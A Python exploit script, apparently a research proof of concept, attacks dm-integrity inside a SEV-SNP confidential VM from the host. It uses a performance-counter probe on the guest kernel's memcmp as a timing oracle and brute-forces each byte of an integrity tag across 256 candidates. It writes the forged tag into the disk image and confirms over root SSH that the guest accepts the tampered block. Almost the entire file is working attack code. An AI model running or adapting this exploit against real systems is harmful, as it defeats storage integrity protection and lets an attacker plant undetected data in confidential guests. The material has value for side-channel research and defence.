#!/usr/bin/env python3
import argparse
import os
import re
import select
import subprocess
import sys
import tempfile
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))
import lab

KMAP = 0xFFFFFFFF80000000
PAGE_SHIFT = 12


def log(msg):
    sys.stderr.write("[i1] %s\n" % msg)
    sys.stderr.flush()


def load_symbol(system_map, name):
    with open(system_map) as f:
        for line in f:
            parts = line.split()
            if len(parts) >= 3 and parts[2] == name:
                return int(parts[0], 16)
    raise KeyError("symbol %r not in %s" % (name, system_map))


def va_to_gfn(va, phys_base):
    return (va - KMAP + phys_base) >> PAGE_SHIFT


def memcmp_return_va(vmlinux, rw_tag_va, name):
    try:
        out = subprocess.run(["objdump", "-d", vmlinux, "--start-address=0x%x" % rw_tag_va,
                              "--stop-address=0x%x" % (rw_tag_va + 0x8000)],
                             capture_output=True, text=True, check=True).stdout
    except (OSError, subprocess.CalledProcessError):
        return None
    seen_call = False
    for line in out.splitlines():
        if "call" in line and "<%s>" % name in line:
            seen_call = True
            continue
        if seen_call and ":" in line:
            return int(line.strip().split(":", 1)[0], 16)
    return None


def derive_probe_geometry(system_map, vmlinux, phys_base):
    text = load_symbol(system_map, "_text")
    etext = load_symbol(system_map, "_etext")
    rw_tag = load_symbol(system_map, "dm_integrity_rw_tag")
    try:
        name, memcmp = "npfsm_memcmp", load_symbol(system_map, "npfsm_memcmp")
    except KeyError:
        name, memcmp = "memcmp", load_symbol(system_map, "memcmp")
    r_base = va_to_gfn(text, phys_base)
    ret = memcmp_return_va(vmlinux, rw_tag_va=rw_tag, name=name) if vmlinux else None
    alpha = va_to_gfn(ret, phys_base) if ret else va_to_gfn(rw_tag, phys_base)
    try:
        e0 = va_to_gfn(load_symbol(system_map, "__entry_text_start"), phys_base)
        e1 = va_to_gfn(load_symbol(system_map, "__irqentry_text_end"), phys_base)
        entry = (e0, e1 - e0 + 1)
    except KeyError:
        entry = (0x1800, 2)
    return alpha, va_to_gfn(memcmp, phys_base), r_base, va_to_gfn(etext, phys_base) - r_base + 1, entry[0], entry[1]


class Oracle:
    def __init__(self, args, geom):
        self.pid, self.mapper, self.port, self.repeats = args.pid, args.mapper, args.port, args.repeats
        self.ssh = ["ssh", "-p", str(args.port), "-o", "StrictHostKeyChecking=no",
                    "-o", "UserKnownHostsFile=/dev/null", "-o", "LogLevel=ERROR",
                    "-o", "BatchMode=yes", "-o", "ConnectTimeout=10",
                    "-o", "ControlMaster=auto", "-o", "ControlPath=/tmp/rip-ssh-%d/%%C" % os.getuid(),
                    "-o", "ControlPersist=60", "root@localhost"]
        alpha, beta, r_base, r_count, e_base, e_count = geom
        self.probe = os.path.basename(args.probe)
        self.probe_args = [args.probe, "--pid", str(args.pid),
                           "--alpha", "0x%x" % alpha, "--beta", "0x%x" % beta,
                           "--r-base", "0x%x" % r_base, "--r-count", "0x%x" % r_count,
                           "--entry-base", "0x%x" % e_base, "--entry-count", str(e_count),
                           "--expected-ord", "0", "--release", "--match-clean",
                           "--a-first",
                           "--no-entry-np",
                           "--max-events", "200000", "--quiet"]
        subprocess.run(self.ssh + ["blockdev --setra 0 /dev/mapper/%s 2>/dev/null; "
                                   "echo 3 > /proc/sys/vm/drop_caches" % self.mapper], capture_output=True)

    def read_cmd(self, block, block_size):
        return ("echo 1 > /proc/sys/vm/drop_caches; dd if=/dev/mapper/%s bs=%d count=1 skip=%d "
                "of=/dev/null status=none; echo rc=$?" % (self.mapper, block_size, block))

    def read_block(self, block, block_size):
        r = subprocess.run(self.ssh + [self.read_cmd(block, block_size)], capture_output=True, text=True)
        return "rc=0" in r.stdout

    @staticmethod
    def wait_text(path, proc, needle, seconds):
        deadline = time.monotonic() + seconds
        while time.monotonic() < deadline:
            try:
                if needle in open(path).read():
                    return True
            except OSError:
                pass
            if proc.poll() is not None:
                return False
            time.sleep(0.002)
        return False

    @staticmethod
    def stop(proc, pkill_name=None):
        if proc.poll() is None:
            proc.terminate()
            try:
                proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                if pkill_name:
                    subprocess.run(["sudo", "pkill", "-TERM", "-x", pkill_name], capture_output=True)
                try:
                    proc.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    proc.kill()

    def memcmp_instr(self, block, block_size):
        return min(self.measure_once(block, block_size) for _ in range(self.repeats))

    def measure_once(self, block, block_size):
        for attempt in range(6):
            script = ("exec 3</dev/mapper/%s; echo ready; head -c1 >/dev/null; %s; exec 3>&-; echo done"
                      % (self.mapper, self.read_cmd(block, block_size)))
            with tempfile.NamedTemporaryFile("r", delete=False) as tf:
                out_path = tf.name
            with open(out_path, "w") as out:
                probe = subprocess.Popen(["sudo", *self.probe_args], stdout=out, stderr=subprocess.STDOUT)
            guest = subprocess.Popen(self.ssh + [script], stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                     stderr=subprocess.DEVNULL, text=True)
            try:
                if self.readline(guest, 60) != "ready":
                    raise RuntimeError("the guest could not open /dev/mapper/%s" % self.mapper)
                if not self.wait_text(out_path, probe, "armed", 10):
                    raise RuntimeError("pmc_probe did not arm (rc=%s)" % probe.poll())
                guest.stdin.write("\n")
                guest.stdin.flush()
                guest.wait(timeout=120)
                try:
                    probe.wait(timeout=10)
                except subprocess.TimeoutExpired:
                    self.stop(probe, self.probe)
                with open(out_path) as f:
                    text = f.read()
            finally:
                self.stop(guest)
                self.stop(probe, self.probe)
                os.unlink(out_path)
            m = re.search(r"\[hit\] ord=\d+ pmc=(\d+) (CLEAN|dirty)", text)
            if m and m.group(2) == "CLEAN":
                return int(m.group(1))
            log("measurement %d for block %d had no clean hop (%s); retrying"
                % (attempt + 1, block, "interrupted" if m else "no hit"))
        raise RuntimeError("no clean memcmp measurement for block %d after 6 attempts" % block)

    @staticmethod
    def readline(proc, timeout):
        ready = select.select([proc.stdout], [], [], timeout)[0]
        return proc.stdout.readline().strip() if ready else ""


def decide(position, samples):
    values = sorted(samples.items(), key=lambda kv: kv[1])
    return (values[-1] if position % 8 != 7 else values[0])[0]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--image", required=True)
    ap.add_argument("--pid", type=int, required=True)
    ap.add_argument("--probe", required=True)
    ap.add_argument("--system-map", required=True)
    ap.add_argument("--vmlinux")
    ap.add_argument("--phys-base", required=True)
    ap.add_argument("--mapper", default="fi_int")
    ap.add_argument("--port", type=int, default=2222)
    ap.add_argument("--key", help="host copy of the integrity key, only to cross-check the result")
    ap.add_argument("--max-blocks", type=int, default=16)
    ap.add_argument("--repeats", type=int, default=1, help="samples per candidate, reduced to the minimum")
    g = ap.add_mutually_exclusive_group(required=True)
    g.add_argument("--patch", action="append", metavar="BLK:OFF:HEX")
    g.add_argument("--rand", action="append", metavar="BLK:OFF:COUNT")
    g.add_argument("--rand-file", metavar="FILE")
    args = ap.parse_args()

    geom = lab.layout(lab.read_superblock(args.image))
    bs, ts = geom["spb"] * 512, geom["tag"]
    targets = []
    for spec in args.patch or []:
        b, o, h = spec.split(":")
        targets.append((int(b), int(o), bytes.fromhex(h)))
    for spec in args.rand or []:
        b, o, n = (int(x) for x in spec.split(":"))
        targets.append((b, o, os.urandom(n)))
    if args.rand_file:
        targets += [(int(line.split("#", 1)[0]), 0, os.urandom(bs)) for line in open(args.rand_file)
                    if line.split("#", 1)[0].strip()]
    by_block = {}
    for block, off, content in targets:
        by_block.setdefault(block, []).append((off, content))
    if len(by_block) > args.max_blocks:
        sys.exit("[i1] %d target blocks exceed --max-blocks=%d: each needs %d measurements"
                 % (len(by_block), args.max_blocks, ts * 256))
    if not os.path.exists("/dev/npfsm"):
        sys.exit("[i1] /dev/npfsm missing: needs the NPFSM host kernel + npfsm.ko (SEV-SNP host)")
    oracle = Oracle(args, derive_probe_geometry(args.system_map, args.vmlinux,
                                                int(open(args.phys_base).read().strip(), 0)))
    key = open(args.key, "rb").read() if args.key else None
    lab.write_targets(args.image, targets, "stale")
    sb = lab.read_superblock(args.image)
    fd = os.open(args.image, os.O_RDWR)
    t0 = time.time()
    done = 0
    log("%d block(s), %d-byte tags: %d measurements each" % (len(by_block), ts, ts * 256))
    for block in sorted(by_block):
        data_off, tag_off = lab.locate(geom, block)
        data = os.pread(fd, bs, data_off)
        truth = lab.forge_tag(key, sb, block, data)[:ts] if key else None
        tag = bytearray(ts)
        for p in range(ts):
            samples = {}
            for c in range(256):
                tag[p] = c
                os.pwrite(fd, bytes(tag[:p + 1]), tag_off)
                os.fsync(fd)
                samples[c] = oracle.memcmp_instr(block, bs)
                done += 1
            tag[p] = decide(p, samples)
            ordered = sorted(samples.values())
            log("block %d byte %2d/%d -> 0x%02x%s  (min %d, max %d, %.0fs elapsed, %.2fs/measurement)"
                % (block, p + 1, ts, tag[p], "" if truth is None or tag[p] == truth[p]
                   else "  MISMATCH: key-derived byte is 0x%02x" % truth[p],
                   ordered[0], ordered[-1], time.time() - t0, (time.time() - t0) / done))
        os.pwrite(fd, bytes(tag), tag_off)
        os.fsync(fd)
        accepted = oracle.read_block(block, bs)
        verdict = ""
        if truth is not None:
            verdict = (" ; matches the key-derived tag" if bytes(tag) == truth
                       else " ; DIFFERS from the key-derived tag")
        log("block %d: recovered tag %s ; dm-integrity %s%s"
            % (block, tag.hex(), "ACCEPTED it (read served)" if accepted else "still rejects it", verdict))
        if not accepted:
            sys.exit("[i1] block %d: recovered tag not accepted -- oracle measurements unreliable on this run" % block)


if __name__ == "__main__":
    main()
